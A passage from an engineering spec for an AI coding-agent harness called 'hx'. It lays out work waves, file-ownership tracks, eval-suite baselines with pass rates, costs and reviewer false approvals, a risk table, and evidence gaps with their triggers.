| Q58.2 | If the model also fails without stream, the call falls into the fallback chain | `test/kernel/llm.test.ts` "…cai na cadeia de fallback" |
| Q58.3 | `bun run check` green; CI green on GitHub | `gh run list --branch fix/stream-options-gpt-oss` |
### Wave 18 — eval suite with real observatório tasks

#### Q59 · `observatorio` suite: packaged real cases and false approval measured per attempt
- **Origin:** operator's request (2026-10-05): case 08 of the smoke suite had 3 `completed` attempts with the reviewer approving and the oracle failing (§8.1, M2); the same day, os-study-planner stopped being hx's test project. Final scope: freeze the smoke suite, build 3–4 cases from real observatório tasks with their history and measure false approval per attempt.
- **Proposal (delivered):** (1) `reviewApproved`/`falseApproval` per attempt and `falseApprovals` in the summary; run, diff and oracle archived (A71). (2) Packaged case `repo/` + `oracle/` + `reference/` + `origin` (A72) and `--check-oracles` that also requires a pass on the reference. (3) Three cases — `01-runs-reais` (F1b), `02-api-de-runs` (F2), `03-payload-api` (F3d-3, API) — with an oracle by contract (A73, A74). (4) `hx eval` runs the real agent again under Q48's lock (A70). (5) hx tests that depend on the os-study-planner checkout skip with the reason in the name.
- **Files:** `src/eval/{agent,runner,summary,suite,types,workspace}.ts`, `src/cli-commands/eval.ts`, `evals/observatorio/**`, `evals/.gitignore`, `bunfig.toml`, `test/eval/{observatorio,runner,summary,oracle-failures,cases,oracles}.test.ts`, `test/eval/oracle-helpers.ts`, `evals/baselines/baseline-observatorio-50b2f1b.json`
- **Effort** M · **Risk** §12.2 · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q59.1 | `observatorio` suite with 3 cases; each oracle fails on the initial tree (through the hidden tests) and passes with the reference; a partial solution and an edited fixture are failed | `bun src/cli.ts eval observatorio --check-oracles`; `test/eval/observatorio.test.ts` |
| Q59.2 | The suite's first baseline recorded; smoke suite and old baselines intact | `evals/baselines/baseline-observatorio-50b2f1b.json`; `git diff main -- evals/smoke evals/baselines/baseline-df34c2d.json evals/baselines/baseline-f05ae73.json` empty |
| Q59.3 | Every attempt records the reviewer's verdict and the false approval; the summary counts them | `test/eval/runner.test.ts` "Q59/M2"; `test/eval/summary.test.ts` "Q59/M2"; field `falseApproval` in the baseline |
| Q59.4 | Without the os-study-planner checkout, the smoke tests skip with the reason, without failing | `HX_EVAL_REPOS=/tmp/sem-repos bun test test/eval` → 0 failures, block name with "[pulado: checkout do os-study-planner ausente …]" |
| Q59.5 | `hx eval` with the real agent runs under Q48's lock | `test/eval/runner.test.ts` "Q59/A70"; baseline with tokens > 0 |
| Q59.6 | Q59 with A70–A74, §8.2, `evals/README.md` and HANDOFF updated | `bun src/cli.ts wiki lint` without error |
| Q59.7 | `bun run check` green; CI green on GitHub | `gh run list --branch feat/eval-observatorio` |

### Wave 19 — exhausted quota is not requested again

#### Q60 · An exhausted-quota 429 is remembered like `model_not_found`
- **Origin:** Q59's baseline (2026-10-05): with the Codex account out of quota, the proxy returned 429 `usage_limit_reached` for `gpt-5.6-terra` and the reviewer fell to `claude-sonnet-5` after requesting the primary again on every call.
- **Proposal (delivered):** A75.
- **Files:** `src/kernel/llm.ts`, `test/kernel/llm-medicao.test.ts`
- **Effort** P · **Risk** detection is by the text of the provider's message (§12.2) · **P2** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q60.1 | After an exhausted-quota 429, the following calls go straight to the fallback for 15 min; once the period is over, the primary model is requested again | `test/kernel/llm-medicao.test.ts` "Q60: 429 de cota esgotada…" |
| Q60.2 | An ordinary 429 (rate limit) falls to the fallback only on that call; the next one asks for the primary again | `test/kernel/llm-medicao.test.ts` "Q60: 429 de rate limit…" |
| Q60.3 | `bun run check` green; CI green on GitHub | `gh run list --branch worktree-quota-429` (run 37400568310) |

### Wave 20 — expanded observatorio suite and measured pending items

#### Q61 · Six cases, a gate that sees a red test, a reviewer that always gives a verdict
- **Origin:** risks of Q59 (§9): suite at the ceiling (3 cases, k=1), reviewer without a verdict in case 03, hidden solution readable with the local backend.
- **Proposal (delivered):** A76–A79.
- **Files:** `evals/observatorio/{04-evals-api,05-agregados-alertas,06-proxy}/`, `evals/observatorio/lib.sh`, `evals/README.md`, `src/eval/runner.ts`, `src/kernel/loop.ts`, `src/subagents/profiles.ts`, `.ai/agents/reviewer.md`, tests in `test/eval/` and `test/kernel/loop.test.ts`
- **Effort** M · **Risk** unfair new oracles (A73) → each one proves failure at the start, pass on the reference and fails a partial solution · **P1** · **Implemented, except Q61.5** — the k=3 baseline stopped at 7 of 18 attempts (7 PASS: 01 and 02 complete and 03 #1, all with `claude-sonnet-5-5` as main) because CLIProxy removed `claude-sonnet-5-5` from the catalog on 2026-10-06; with the `claude-sonnet-5` fallback the baseline would mix two models. Resumes when the model comes back

| # | Criterion | How to verify |
|---|---|---|
| Q61.1 | Six cases; each oracle fails on the initial tree and passes on the reference with all of the room's tests green | `bun src/cli.ts eval observatorio --check-oracles`; `test/eval/observatorio.test.ts` |
| Q61.2 | A red test from the agent fails the gate even with green tests above the minimum | `test/eval/observatorio.test.ts` "Q61: teste vermelho…" |
| Q61.3 | At the iteration limit the reviewer receives a final turn without tools and returns the verdict; a profile without the mark keeps exiting through `max_iterations` | `test/kernel/loop.test.ts` "Q61" |
| Q61.4 | A case with `reference/` does not run with the `local` backend; with the jail it runs | `test/eval/oracle-failures.test.ts` "Q61" |
| Q61.5 | New baseline of the suite with k=3 recorded (**done**: k=3 baseline recorded (2026-10-08): `evals/baselines/baseline-observatorio-ff451f3.json` — 6 cases × 3 = 18 valid attempts, pass@1 55.6% (10 passes, 9 clean), passK 2/6, **6 false approvals** by the reviewer, US$ 9.70 (US$ 0.97 per solved), cache 86.4%, 3 failures of class `agent`. "Before" reference for the new profiles (`4f87aef`)) | `evals/baselines/baseline-observatorio-<sha>.json` (§8.2) |
| Q61.6 | `bun run check` green; CI green on GitHub | `gh run list --branch worktree-evals-ampliar` |

#### Q62 · Conditioned pending items measured with real data
- **Origin:** operator's request (2026-10-06) to resolve SPEC-0013's pending items.
- **Proposal (delivered):** A80. No trigger fired; the closed items carry the marker **Closed with data (Q62)** and §11 has the numbers.
- **Files:** this spec, `evals/tools/gatilhos-q62/`
- **Effort** P · **Risk** the sample is from one operator and three projects · **P2** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q62.1 | Each conditioned item with a measured number, sample and verdict | §11 and A80 |
| Q62.2 | Reproducible numbers | `python3 evals/tools/gatilhos-q62/medir.py` (combined edit_file ERROR 1.47%) |

## 7. Waves and tracks

Rules: each track is a subagent task in its own worktree (ADR-0014), in the
TAREFA.md format, with the inherited `Qnn.k` criteria. Tracks of a wave do not
share files; within a track the order is sequential; every track closes with
`bun run check`. Test files follow the track's source file. "→ after Tn"
indicates an ordered merge within the wave (an interface dependency, not a file one).

### Wave 1 — P0: truth, security, cost and failures

| Track | Items (order) | Exclusive files |
|---|---|---|
| W1-T1 **owner of the loop** | Q03 (loop + `effect`) → Q09 (the 2 emits) | `src/kernel/loop.ts`, `src/tools/registry.ts`; tests `test/kernel/loop.test.ts`, `test/tools/registry.test.ts` |
| W1-T2 workflow | Q01 → Q02 → Q08 | `src/workflows/implement.ts`, `src/workflows/runner.ts`, `src/workflows/types.ts`, `src/orchestrator/machine.ts`, `src/kernel/runners.ts`, `src/kernel/preflight.ts` (new); tests `test/workflows/*`, `test/orchestrator/*`, `test/kernel/preflight.test.ts` |
| W1-T3 shell/ops | Q04 → Q05 → Q03 (`run_command`'s `effect`, → after W1-T1) | `src/tools/shell.ts`, `src/operations/local.ts`, `src/operations/jail.ts`, `src/operations/container.ts`; tests `test/tools/shell.test.ts`, `test/operations/*` |
| W1-T4 llm/cost | Q07 → Q06 | `src/kernel/llm.ts`, `src/kernel/models.ts`, `src/kernel/budget.ts`, `src/cli-commands/init.ts`, `src/cli.ts`, `docs/adr/ADR-0011-*.md`; tests `test/kernel/{llm,fallback,models,budget}.test.ts`, `test/cli.test.ts`, `test/cli-commands/init.test.ts` |
| W1-T5 redaction | Q09 (core) | `src/kernel/events.ts`, `src/kernel/redact.ts` (new), `src/observability/langfuse.ts`, `src/workers/runner.ts`; tests `test/kernel/events*.test.ts`, `test/observability/*`, `test/workers/runner.test.ts` |

**Exit criterion of wave 1:** (1) all criteria Q01–Q09 green by test;
(2) `bun run check` green on `main` after the 5 merges; (3) a real `hx run` on
os-study-planner (with an authenticated CLIProxy — an operator operation) has
`spend.usdEquivalent > 0`, `jq 'select(.input)' events.jsonl` empty, and with the proxy
brought down the report carries `failureClass = provider`; (4) the amendment to ADR-0011 is
merged. Without (3) for lack of a proxy, the wave closes with a fake-LLM e2e and (3) becomes
a precondition of wave 2.

### Wave 2 — measure

| Track | Items | Exclusive files |
|---|---|---|
| W2-T1 eval | Q11 | `src/eval/*` (new), `src/cli-commands/eval.ts` (new), `evals/` (new), `evals/baselines/` (new); tests `test/eval/*` |
| W2-T2 llm/cache | Q12 → Q13 | `src/kernel/llm.ts`, `src/kernel/tape.ts` (new), `src/kernel/budget.ts`; tests `test/kernel/{llm,tape,budget}.test.ts`, and the Q12.2 snapshot test in `test/kernel/prefix.test.ts` (new — does not touch `loop.test.ts`) |
| W2-T3 cli/doctor | Q10 → Q14 → dispatch of `eval`/`stats` (→ after W2-T1) | `src/cli.ts`, `src/cli-commands/stats.ts` (new), `src/orchestrator/machine.ts`, `src/skills/*`, `src/config/index.ts`, `.ai/agents/*.md`; tests `test/cli.test.ts`, `test/cli-commands/stats.test.ts`, `test/orchestrator/e2e-fake-llm.test.ts` |
| W2-T4 subagents | Q15 | `src/tools/subagent.ts`, `src/tools/team.ts`, `src/hooks/registry.ts`; tests `test/tools/{subagent,team}.test.ts`, `test/hooks/registry.test.ts` |

No track of wave 2 touches `src/kernel/loop.ts`.

**Exit criterion of wave 2:** k=3 baseline of the 5 rooms versioned in `evals/baselines/`
(Q11.7) with a bootstrap interval; `hx eval smoke --check-oracles` fails on all 5 tasks
on the initial repo (Q11.2); `cacheHitRate` present in the report (or L6 closed
negatively, Q12.3); `bun run check` green.

### Wave 3 — loop robustness (each item measured against the baseline)

| Track | Items | Exclusive files |
|---|---|---|
| W3-T1 **owner of the loop** | Q16 → Q19 (parse) → Q17 (loop, → after W3-T2) → Q18 → Q20 (loop, → after W3-T4) | `src/kernel/loop.ts`, `src/kernel/repetition.ts` (new), `src/subagents/profiles.ts`; tests `test/kernel/{loop,repetition}.test.ts`, `test/subagents/profiles.test.ts` |
| W3-T2 llm | Q17 (`finishReason`) | `src/kernel/llm.ts`; `test/kernel/llm.test.ts` |
| W3-T3 hooks | Q19 (registry/loader) | `src/hooks/registry.ts`, `src/hooks/loader.ts`; `test/hooks/*` |
| W3-T4 ops/tools | Q20 (signal and deadline) | `src/operations/*.ts`, `src/tools/registry.ts`, `src/tools/shell.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`; `test/operations/*`, `test/tools/*` |
| W3-T5 workflow | Q21 → Q22 → Q23 | `src/validation/gates.ts`, `src/workflows/implement.ts`, `src/workflows/runner.ts`, `src/orchestrator/machine.ts`, `src/orchestrator/handoff.ts` (new); `test/validation/*`, `test/workflows/*`, `test/orchestrator/*` |

**Exit criterion of wave 3:** A×B against the baseline (k=3) without a pass@1 regression
outside the noise; cost per solved task reported; `halted_no_progress` +
`repetition_limit` + `time_limit` appear with the correct `failureClass` in the tests;
`bun run check` green.

### Wave 4 — durable and conditioned P2

| Track | Items | Exclusive files |
|---|---|---|
| W4-T1 **owner of the loop** + fs | Q27 → Q26 (check; cascade only with data) → Q29 (only with data) → Q33 (only with data) | `src/kernel/loop.ts`, `src/tools/fs.ts`; `test/kernel/loop.test.ts`, `test/tools/fs.test.ts` |
| W4-T2 permissions | Q28 (shell/registry) | `src/tools/shell.ts`, `src/tools/registry.ts`; `test/tools/{shell,registry}.test.ts` |
| W4-T3 durable | Q24 → Q25 → Q28 (flag `--unsafe-yolo`, → after W4-T2) | `src/orchestrator/machine.ts`, `src/workflows/runner.ts`, `src/kernel/snapshot.ts` (new), `src/cli.ts`; `test/workflows/*`, `test/kernel/snapshot.test.ts`, `test/cli.test.ts` |
| W4-T4 isolation | Q30 | `src/tools/team.ts`, `src/operations/worktree.ts` (new); `test/tools/team.test.ts` |
| W4-T5 backend | Q31 (after the operator's decision) | `src/config/index.ts`, `src/cli-commands/init.ts`; `test/config.test.ts`, `test/cli-commands/init.test.ts` |
| W4-T6 project hooks | Q32 | `.ai/hooks/*`, `package.json`, `biome.json`; `test/hooks/security-monitor.test.ts` (new) |

**Exit criterion of wave 4:** Q24.1–Q24.3 green; a real run aborted in
IMPLEMENT is resumed and completed; conditioned items (Q26 cascade, Q29, Q33) have in the
PR the A×B report that justifies them or are recorded as "does not go in" with the
number; `bun run check` green.

### Wave 5 — P3 backlog

| Track | Items | Exclusive files |
|---|---|---|
| W5-T1 | Q34 | `src/tools/subagent.ts`, `src/tools/team.ts`, `src/subagents/profiles.ts` |
| W5-T2 | Q35 | `src/kernel/compaction.ts` |
| W5-T3 | Q37 → Q36 (only with the §11 trigger) | `src/config/index.ts`, `src/orchestrator/machine.ts`, `src/workflows/implement.ts` |
| W5-T4 | Q38 (alone: G and a security boundary) | `src/operations/jail.ts`, `src/workers/runner.ts` |
| W5-T5 | Q39 | `src/cli-commands/stats.ts` |

**Exit criterion of wave 5:** each item with its criteria green or postponed with a
recorded trigger; none regresses the suite.

### Wave 6 — coexistence of wiki × ai-memory × compaction × cache × ai-jail

| Track | Items | Exclusive files |
|---|---|---|
| W6-T1 wiki/git | Q40 (done) | `src/workflows/wiki.ts`, `src/workflows/spec.ts`; `test/workflows/wiki-git.test.ts` |
| W6-T2 memory | Q43 (done, with Q43.5) | `src/memory/exporter.ts`, `src/cli.ts` (only `doctor`), `src/orchestrator/machine.ts` (only the exporter's wiring); `test/memory/exporter.test.ts`, `test/cli.test.ts` |
| W6-T3 guard | Q42 (done) | `test/kernel/compaction-wiki.test.ts` |
| W6-T4 docs | Q47 (done) | `docs/adr/ADR-0021-*.md`, `AGENTS.md` (until 2026-10-06 in .ai/) |
| W6-T5 cache | Q41 (after Q12) | `src/wiki/briefing.ts`, `src/orchestrator/machine.ts` (`contextBlock`) |
| — | Q44 (done, after Q31), Q45 (with Q24, W4-T3), Q46 (with data) | see each item |

W6-T1 to W6-T4 do not touch `src/kernel/loop.ts`, `llm.ts`, `budget.ts`, `src/tools/` nor
`src/eval/`, so they run in parallel with wave 2. W6-T5 shares `machine.ts` with W2-T3 and
only starts after it.

**Exit criterion of wave 6:** Q40.1–Q40.4, Q42.1–Q42.3, Q43.1–Q43.5, Q44 (except Q44.2, real
run), Q47.1–Q47.2 green; `bun run check` green; Q41 and Q46 with a trigger recorded in §11.
**Met** in `7896c4d`.

### Wave 7 — governance of machine resources

| Track | Items | Exclusive files |
|---|---|---|
| W7-T1 resources | Q48 (done) | `src/kernel/resources.ts`; `src/cli.ts` (governance of the heavy commands and `doctor`), `src/workflows/runner.ts` (admission and OOM), `src/orchestrator/machine.ts` (wiring), `src/config/index.ts` (`[resources]`) |

Does not touch `src/kernel/loop.ts` (D6), `llm.ts` nor `src/tools/`.

### Wave 8 — lifecycle of the ai-memory memory

| Track | Items | Exclusive files |
|---|---|---|
| W8-T1 memory | Q49 (done) | `src/memory/`, `src/cli-commands/memory.ts`; `src/config/index.ts` (`[memory]`), `src/orchestrator/machine.ts` (wiring), `src/cli.ts` (`hx memory`, `flushMemory`, doctor) |

Does not touch `src/workflows/` (A25: the closing lives in `run_end`, not in `wikiCloseout`).

### Wave 9 — network as a profile permission

| Track | Items | Exclusive files |
|---|---|---|
| NET network per profile | Q50 (done) | `src/tools/web.ts` (new), `src/operations/jail.ts` (`jailArgv`), `src/subagents/profiles.ts`, `src/workers/{profiles,config,capabilities,runner}.ts`; `src/orchestrator/machine.ts` (wiring), `src/cli.ts` (doctor), `src/observability/langfuse.ts` |

Does not touch `src/kernel/loop.ts` (D6): the network tools are ordinary `Tool`s and the logging comes from them.

### Wave 10 — inactivity limit separate from total time

| Track | Items | Exclusive files |
|---|---|---|
| IDLE inactivity | Q51 (done) | `src/kernel/idle.ts` (new), `src/kernel/budget.ts`, `src/config/index.ts` (`[budget]`, `[budget_agentic]`), `src/workflows/{runner,types}.ts`, `src/orchestrator/machine.ts` (wiring), `src/prompts/run-context.ts`, `src/cli.ts` (doctor) |

Does not touch `src/kernel/loop.ts` (D6): the watchdog sees the `EventLog` and stops the run through S1's `AbortController`.

### Wave 11 — honest agentic mode

| Track | Items | Exclusive files |
|---|---|---|
| AG honest agentic | Q52 (done) | `src/orchestrator/agentic-outcome.ts` (new), `src/tools/agentic.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`, `src/config/index.ts` (`[git]`), `.ai/agents/manager.md`; `src/orchestrator/machine.ts` (`runAgentic`, `finishAgentic`) |

Does not touch `src/kernel/loop.ts` (D6) nor `src/kernel/budget.ts`: the slice rule is the same, only the source ceiling changes.

### Wave 13 — per-call measurement and proxy noise

| Track | Items | Exclusive files |
|---|---|---|
| LLM19 measurement and proxy | Q54 (done) | `src/kernel/llm.ts`, `src/tools/registry.ts`, `src/config/index.ts` (`DEFAULT_FALLBACK_MODELS`), `src/cli.ts` (doctor), `test/cli.test.ts`; `src/kernel/loop.ts` (only the `llm_call` payload), `src/tools/subagent.ts`, `src/tools/team.ts`, `src/observability/langfuse.ts`, `src/orchestrator/machine.ts` (`onEvent`) |

### 7.1 Track × file matrix (sources shared across waves)

Only files that appear in more than one track **in different waves**; in each row,
at most one track per wave.

| File | Wave 1 | Wave 2 | Wave 3 | Wave 4 | Wave 5 |
|---|---|---|---|---|---|
| `src/kernel/loop.ts` | T1 | — | T1 | T1 | — |
| `src/tools/registry.ts` | T1 | — | T4 | T2 | — |
| `src/tools/shell.ts` | T3 | — | T4 | T2 | — |
| `src/kernel/llm.ts` | T4 | T2 | T2 | — | — |
| `src/kernel/budget.ts` | T4 | T2 | — | — | — |
| `src/orchestrator/machine.ts` | T2 | T3 | T5 | T3 | T3 |
| `src/workflows/implement.ts` | T2 | — | T5 | — | T3 |
| `src/workflows/runner.ts` | T2 | — | T5 | T3 | — |
| `src/cli.ts` | T4 | T3 | — | T3 | — |
| `src/config/index.ts` | — | T3 | — | T5 | T3 |
| `src/tools/team.ts` | — | T4 | T4 | T4 | T1 |
| `src/tools/subagent.ts` | — | T4 | T4 | — | T1 |
| `src/hooks/registry.ts` | — | T4 | T3 | — | — |
| `src/operations/jail.ts` | T3 | — | T4 | — | T4 |
| `src/workers/runner.ts` | T5 | — | — | — | T4 |
| `src/subagents/profiles.ts` | — | — | T1 | — | T1 |

Wave 6: `src/workflows/spec.ts`/`wiki.ts` (W6-T1), `src/cli.ts` and `machine.ts` (W6-T2, only
`doctor` and the exporter's wiring) — `cli.ts` and `machine.ts` also belong to W2-T3; the
wave 6 merge comes first, with a small, localized textual conflict.

## 8. Measurement

Q11's suite is the instrument of waves 3–5. Rules:

1. **Tasks:** the 5 rooms of the `os-study-planner` demo (01 Visão geral, 02, 03, 04,
   05 Simulados), each with a `task.md` in the TAREFA.md format, a fixed `repo@sha`
   (prior to the alignment already merged) and a `check.sh` that fails on that sha.
2. **Baseline:** `evals/baselines/baseline-<sha-do-hx>.json`, k=3, generated at the end of wave 2
   with wave 2's hx. Every later comparison runs the same tasks and models.
3. **Metrics per task:** pass@1, pass^3, `usdEquivalent`, cost per solved
   task, uncached tokens, `cacheHitRate`, iterations per phase, `wall_s`,
   `failureClass`, rate of `edit_file` ERRO and `run_command` BLOQUEADO.
4. **Exclusions:** `provider`/`config` attempts leave the denominator and are reported
   separately; if > 1/3 of the attempts, the comparison is invalid.
5. **Decision:** a difference within the bootstrap interval = "within the noise" (it
   proves neither gain nor loss). Regression = pass@1 drops > 1 task or USD rises > 25%.

| Wave | Hypothesis measured | Decisive metric |
|---|---|---|
| 1 (pre-baseline) | Honest outcomes | No. of attempts with `outcome = completed` and the oracle failing → must be 0 |
| 3 | Q16/Q18/Q20 do not make things worse; Q22/Q23 reduce cost | pass@1 without regression; iterations of CORRECT and of the reviewer; USD/solved task |
| 3 | Q12 + Q18 do not break the cache | `cacheHitRate` does not drop |
| 4 | Q26 cascade, Q28 escalation, Q29, Q33 only go in with data | Q11.6 (ERRO ≥ 5%, frequent BLOQUEADO), tokens/task, `wall_s` |
| 5 | Q35/Q36 | only with compaction firing or the §11 trigger |

### 8.1 Post-audit measurement

Round of 2026-10-03 on `main` @ `df34c2d`, default `jail` backend (the suite's overlay
does not declare a backend), real CLIProxy, `claude-sonnet-5`, k=3, cases 01–08. Baseline versioned
in `evals/baselines/baseline-df34c2d.json`; the previous one (`baseline-f05ae73.json`, cases 01–05) stays
as it is for comparison. Cost in API-equivalent USD.

| Metric | `df34c2d` (01–08) |
|---|---|
| Valid attempts | 24 of 24 (0 excluded for provider/config) |
| pass@1 / pass^k | 87.5% (7 of 8 tasks) / 7 of 8 |
| Attempts approved by the oracle | 21 of 24; clean 19 of 21 (03 #1 and 05 #1 passed with `completed_unreviewed`/agent) |
| Cost | USD 11.47 in total; USD 0.55 per solved task |
| Tokens | 9.74 M (0.91 M uncached); `cacheHitRate` 90.2% |
| Averages per attempt | 22.5 iterations; 231 s |
| Tools | `edit_file` ERRO 1 of 124 (0.8%); `run_command` BLOQUEADO 42 of 173 (24.3%) |
| Per case | 01–07: 3 of 3 each; **08: 0 of 3** |

**Comparison with `baseline-f05ae73`** (`hx eval --compare`, only the 5 cases in common): tasks
solved 5 → 5; tokens per attempt −4.2% (95% CI [−22.9%, +17.2%], within the noise);
`wall_s` 174 → 226 s. The time increase cannot be attributed: the round shared the machine with
six correction tracks in parallel and is the first one with the jail. The comparator's verdict:
within the noise, no regression.

**Findings of the round**

- **M2 violated in case 08.** All three attempts ended `completed`, with green gates and the
  reviewer approving, and the oracle failed them. It is the outcome wave 1 wanted to eliminate
  ("completed" with the contract not met): the reviewer did not catch what the hidden tests
  catch. The JSONL did not say which criterion failed; since `26e5645` the attempt records
  `oracleFailures` and `hx eval` prints the `FALHA` lines. Next step: run case 08
  again to see the criterion and decide between hardening the reviewer or the task.
- **`run_command` BLOQUEADO at 24.3%** (42 of 173) exceeds Q11.6's "frequent BLOQUEADO"
  threshold: it is the data Q26 (cascade) and Q28 asked for. Examples seen in the real runs: the
  reviewer trying `cd /tmp 2>/dev/null; true` and `git log` outside the allowlist.
- **Jail without dependencies in the room.** The round's first attempt (at `7896c4d`) showed the
  agent without `node_modules` inside the jail: the room received a symlink to outside the root, which
  the jail does not mount (`jail.ts` `mountPath`). Fixed in `df34c2d` (reflink copy on disk,
  `HX_EVAL_DIR`); the suite's tests went back to the symlink in `26e5645`.

**Real validation** (clones of `os-study-planner`, `jail` backend, real proxy):

| Scenario | Result |
|---|---|
| Full `hx run`, task A (`calculateRisk` refuses invalid input) | `completed`, reviewer approved, USD 0.12 |
| Full `hx run`, task B (`riskLabel`) | `completed`, reviewer approved, USD 0.14 |
| `hx run --revert <id> --dry-run` | lists the run's 3 files and does not touch the tree |
| Run killed (SIGTERM) after IMPLEMENT → `hx resume` | resumes at VALIDATE and concludes `completed` |
| Run killed in the **first** phase → `hx resume` | before R8: refused ("run sem state.json"); headless `hx run` without signal handling, without report and without seal. After R8 (`8627d94`): SIGINT → exit 130, `halted_user`, report and seal; `hx resume` concludes `completed` (USD 0.11) |

| # | Criterion | How to verify | State |
|---|---|---|---|
| M1 | Baseline 01–08 with k=3 recorded in `evals/baselines/` and compared to `baseline-f05ae73` by the rules of this §8 | `hx eval` (summary and comparator) | done: `baseline-df34c2d.json`, comparison above |
| M2 | No attempt with `outcome = completed` and the oracle failing | `hx eval` summary | **failed**: 3 attempts of case 08 (finding above) |
| M3 | A real `hx run` on the default `jail` backend concludes with green gates, and a real `spec` workflow in a worktree keeps `escopo-docs` green (Q44.2) | `report.json` of the real runs | **done**: real `hx run` (table above) and real `spec` workflow in a worktree (`20261007T105559-261b5e`: DRAFT → VALIDATE → CORRECT → VALIDATE → REVIEW approved; `escopo-docs`, `spec-completa` and `wiki-regressao` green; it produced SPEC-0017) (A85) |

### 8.2 First baseline of the `observatorio` suite (Q59)

Round of 2026-10-06 on `feat/eval-observatorio` @ `50b2f1b`, `jail` backend, real CLIProxy,
`main = claude-sonnet-5-5`, reviewer `gpt-5.6-terra` with a chain to `claude-sonnet-5`, k=1, one
case per invocation (`--only`, a 520 s ceiling per attempt) and the three JSONL files joined into
`evals/baselines/baseline-observatorio-50b2f1b.json`.

| Case | Oracle | Outcome | Reviewer | USD | Tokens | wall_s |
|---|---|---|---|---|---|---|
| 01-runs-reais (F1b) | passed | `completed` | APPROVED | 0.385 | 385,312 | 204 |
| 02-api-de-runs (F2) | passed | `completed` | APPROVED | 0.319 | 254,457 | 163 |
| 03-payload-api (F3d-3) | passed | `completed_unreviewed` | no verdict (12 iterations exhausted) | 0.621 | 643,780 | 379 |

pass@1 100% (3/3), US$ 1.32 in total, **US$ 0.44 per solved task**, cache 83%, 15 iterations
on average, **0 false approvals (M2)**. Findings: `gpt-5.6-terra` answered 429
(`usage_limit_reached`/`model_cooldown`) on every call of the three reviews and the fallback
`claude-sonnet-5` reviewed; in case 03 the reviewer spent its 12 iterations (the profile's `max_iterations`)
reading and the run exited `completed_unreviewed` (class `agent`). Before this round, no attempt
reached the model (A70).

## 9. Risks

| Risk | Mitigation |
|---|---|
| CLIProxy without auth prevents wave 1's real exit criterion and Q11 | an e2e with a fake LLM closes wave 1; wave 2 requires a proxy (recorded as an operator operation in [Overview and where to start](../concepts/visao-geral-e-por-onde-comecar.md)) |
| Q01/Q03 cut runs that used to "pass" | That is the goal; Q11 measures it |
| Q04 breaks commands used by the profiles | Table of cases with the commands from the real runs; the message states the blocked part |
| Outdated catalog price | Date in the table + override by config + `usdKnown` |
| Merge conflicts between tracks | Matrix §7.1; explicit "→ after" dependencies |
| Cost of the suite | 5 tasks, k=3, no parallelism; cost reported per round |

## 10. Acceptance criteria of the spec

| ID | Criterion | How to verify |
|---|---|---|
| S1 | H01–H30 and the 18 improvements of the skeptical review mapped | §5.1 and §5.2 |
| S2 | Each included item has file:line evidence and criteria with "How to verify" | §6 |
| S3 | Tracks of the same wave with disjoint files | §7 and §7.1 |
| S4 | `bun run check` green (only docs change) | command |
| S5 | Q40–Q47 with checked evidence; what was not confirmed is in §4.1 (A12–A18) | §6 Wave 6 and §4.1 |
| S6 | Every finding of the audit of waves 1–5 has a destination: fixed in an R1–R7 track with a test that fails without the fix, or recorded as residual risk | §12 |
| S7 | Post-audit measurement filled in with the 01–08 baseline and the real validation | §8.1 (filled in; M2 failed in case 08, M3 partial) |

## 11. Evidence gaps and triggers

| # | Gap | Trigger / experiment that closes it |
|---|---|---|
| L1 | TB 2.1 scoreboards and "Codex uses 3–4× fewer tokens" only in aggregators | Do not close in hx: no item depends on them. Reopen only if a dossier confirms it at the primary source |
| L2 | Copilot's B1 study without per-pair numbers | Same as L1 |
| L3 | Cursor, Claude Code, Devin, Antigravity: closed core or docs only | No item depends only on them; reopen if a pattern is copied based only on them |
| L4 | Hashline gains (6.7%→68.3%) and code mode's +6.7 pp | **Closed (Q62):** edit ERRO 1.47% (< 5%); the A×B experiment does not pay off |
| L5 | Variance of harness benchmarks | Q11 with k=3 publishes its own variance |
| L6 | Does CLIProxy pass on `cached_tokens`? | **Closed positively** on 2026-10-03 (A13): `prompt_tokens_details.cached_tokens` = 7313 on the 2nd identical call. Q12.3 still confirms it in `events.jsonl` |
| L7 | 50 of 54 run directories without `events.jsonl` | Q14.3 on os-study-planner; Q09.6 eliminates the likely cause (`events.ts:21`) |
| L8 | Real failure rate of `edit_file` and of BLOQUEADO (samples of 8 and 15) | **Closed (Q62):** `edit_file` 2.0% in the real runs (9/445, all `'old' não encontrado`) and 0.4% in the evals (1/236); BLOQUEADO 5.5% real (27/493), 24.3% in the `df34c2d` smoke suite, 3.7% in the observatorio suite |
| L9 | Effect of an exception in a gate on `report.json` | Partially closed (A10); closes with Q08.4 + Q19.1 |
| L10 | Cost semantics via subscription | **Closed** by the operator (D1) |
| L11 | "?" in the Júri matrix are absence of evidence | No experiment in hx; does not block any item |
| L12 | Adoption of the harnesses not measured | Out of scope |
| L13 | The exploration limit (warning 12 / cut 20) never fired in a real run | **Closed (Q62):** cut 3× (`20261005T121853-dc9700`, `20261005T130658-6602e3`, `20261006T003651-79e48c`, all Go TUI tasks) and warning 41× |
| L14 | Compaction never exercised in production (max. 112k tokens/call, Q62) | Q35 only when `compaction` appears in ≥ 1 run of Q11 or of `hx stats` (microcompaction at 150k, compaction at 200k) **2026-10-07:** Q35 was already on `main` (`abe586a`); only the guard tests went in (A81) |
| G1 | Trigger of Q36 (PLAN) | Q11 shows ≥ 2 of 5 tasks failing because of a wrong plan (criteria read and not covered) with measured cost. **Q62:** 0 of 2; the observatorio suite records `oracleFailures` and feeds the count **2026-10-07:** Q36 implemented by the operator's decision (A82); the trigger keeps measuring whether PLAN pays off |
| L15 | ai-memory project scope (A15): `basename` in hx × `shared_slot` on the server | Q43.5; explicit `project` in each project's `[memory]` |
| L16 | The local ai-memory server neither exposes `POST /observe` (404) nor listens on the default port 7077 (A14) | **Closed** in `7fb49bf` and `43ac01d`: search/handoff via MCP Streamable HTTP at `{url}/mcp`, default port 49374, export through the real `POST /hook` |
| G3 | Trigger of Q41 | Q12.1 merged + `cacheHitRate` from ≥ 3 real runs with an active wiki. **Q62:** Q12.1 merged; 0 runs with an active wiki **2026-10-07:** Q41 implemented by the operator's decision (A83); Q41.2 becomes an a posteriori measurement |
| G4 | Trigger of Q44 | **Fired and met:** Q31 decided (D7) and git in a worktree resolved (A12b); lockdown was abandoned for workers (A18) |
